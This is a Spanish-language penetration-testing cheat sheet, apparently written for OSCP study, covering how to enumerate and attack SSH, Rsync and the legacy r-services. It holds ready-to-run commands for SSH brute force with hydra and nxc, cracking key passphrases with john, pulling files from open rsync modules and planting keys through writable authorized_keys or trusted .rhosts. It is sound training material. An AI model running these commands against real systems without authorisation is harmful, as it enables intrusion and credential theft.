# Gestión remota en Linux — SSH (22), Rsync (873), R-Services (512/513/514)

> Protocolos de administración remota de sistemas Unix/Linux. SSH es el rey; Rsync y los R-services son antiguos pero aún aparecen y suelen estar mal configurados.

---

## 🧭 Ruta rápida

1. **SSH (22):** mira métodos de auth. ¿Tienes **clave privada** (de shares/FTP/NFS) o **credenciales**? Úsalas. Si solo password, fuerza bruta dirigida (no rockyou a ciegas).
2. **Rsync (873):** lista módulos; si hay lectura, descarga; si hay **escritura** en `~/.ssh`, mete tu clave → SSH.
3. **R-services (512-514):** ¿`.rhosts` con confianza? → `rlogin`/`rsh` sin contraseña.
- **Deja estos servicios y pasa al siguiente si:** no tienes clave/credencial, Rsync no deja nada y no hay confianza configurada (vuelve a SSH cuando consigas credenciales).

---

## SSH (22)

> Qué buscamos: **versión/algoritmos**, **métodos de autenticación**, **credenciales o clave privada**, y configuraciones débiles.

### Detección
```bash
nmap -p22 -sV -sC $IP
nmap -p22 --script "ssh2-enum-algos,ssh-auth-methods,ssh-hostkey" $IP
ssh-audit $IP                     # auditoría de algoritmos y versión
nc -nv $IP 22                     # banner (SSH-2.0-OpenSSH_x.x)
```
La versión de OpenSSH puede indicar CVEs (p. ej. enumeración de usuarios en versiones antiguas, CVE-2018-15473).

### Métodos de autenticación
```bash
ssh -v <user>@$IP                 # muestra métodos ofrecidos (password, publickey, keyboard-interactive)
```
- Solo `publickey` → necesitas una clave privada (búscala en shares/FTP/backups).
- `password` → candidato a fuerza bruta dirigida.

### Acceso
```bash
ssh <user>@$IP
ssh <user>@$IP -p <puerto>
# con clave privada encontrada
chmod 600 id_rsa
ssh -i id_rsa <user>@$IP
# clave protegida con passphrase → crackéala
ssh2john id_rsa > hash && john --wordlist=/usr/share/wordlists/rockyou.txt hash
# forzar password cuando la clave falla
ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no <user>@$IP
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `ssh -i` | *identity* | clave privada a usar |
| `ssh -p` | *port* | puerto (si no es el 22) |
| `-o PubkeyAuthentication=no` | *option* | fuerza autenticación por contraseña |
| `rsync -av` | *archive, verbose* | copia preservando todo, con detalle |
| `rsync --list-only` | — | solo lista, no descarga |

### Enumeración de usuarios / fuerza bruta
```bash
hydra -l <user> -P /usr/share/wordlists/rockyou.txt ssh://$IP -t 4
hydra -L users.txt -P pass.txt ssh://$IP -t 4
nxc ssh $IP -u users.txt -p pass.txt
```
> ⚠️ OpenSSH moderno ralentiza/limita intentos. En OSCP, prioriza credenciales/claves encontradas sobre rockyou a ciegas.

### Configuraciones débiles
- Clave privada legible en un share/FTP/NFS.
- `authorized_keys` escribible → añade tu clave pública.
- Login de `root` permitido con contraseña débil.
- Reutilización de contraseñas de otros servicios.

---

## Rsync (873)

> Sincronización de archivos. Si expone módulos sin autenticación, puedes **listar y descargar** (o subir) archivos.

```bash
nmap -p873 -sV -sC $IP
nmap -p873 --script rsync-list-modules $IP
# Listar módulos
rsync -av --list-only rsync://$IP/
# Listar contenido de un módulo
rsync -av --list-only rsync://$IP/<modulo>/
# Descargar
rsync -av rsync://$IP/<modulo>/ ./loot/rsync/
# Con credenciales
rsync -av rsync://<user>@$IP/<modulo>/ ./loot/rsync/
```
- Si un módulo es **escribible** y apunta a una ruta sensible (p. ej. `~/.ssh/` de un usuario), sube un `authorized_keys` con tu clave → acceso SSH.

---

## R-Services (rlogin 513, rsh 514, rexec 512)

> Servicios "r" de confianza heredados de Unix. Usan el fichero `.rhosts`/`hosts.equiv` para confiar en hosts/usuarios sin contraseña. Muy inseguros.

```bash
nmap -p512,513,514 -sV -sC $IP
# rlogin: si hay confianza configurada, entras sin contraseña
rlogin $IP -l <user>
# rsh: ejecutar comando directo
rsh $IP -l <user> id
# rexec
# Instala el cliente si falta: apt install rsh-client
```
- Un `.rhosts` con `+ +` confía en **todo el mundo** → acceso directo.
- Comprueba siempre `root` y usuarios comunes.

---

## Qué llevarte

- [ ] SSH: versión, métodos de auth, ¿clave/credenciales?
- [ ] Clave privada encontrada → probada (¿passphrase? crackeada).
- [ ] Rsync: módulos listados, contenido descargado, ¿escritura?
- [ ] R-services: ¿confianza mal configurada? → acceso sin contraseña.
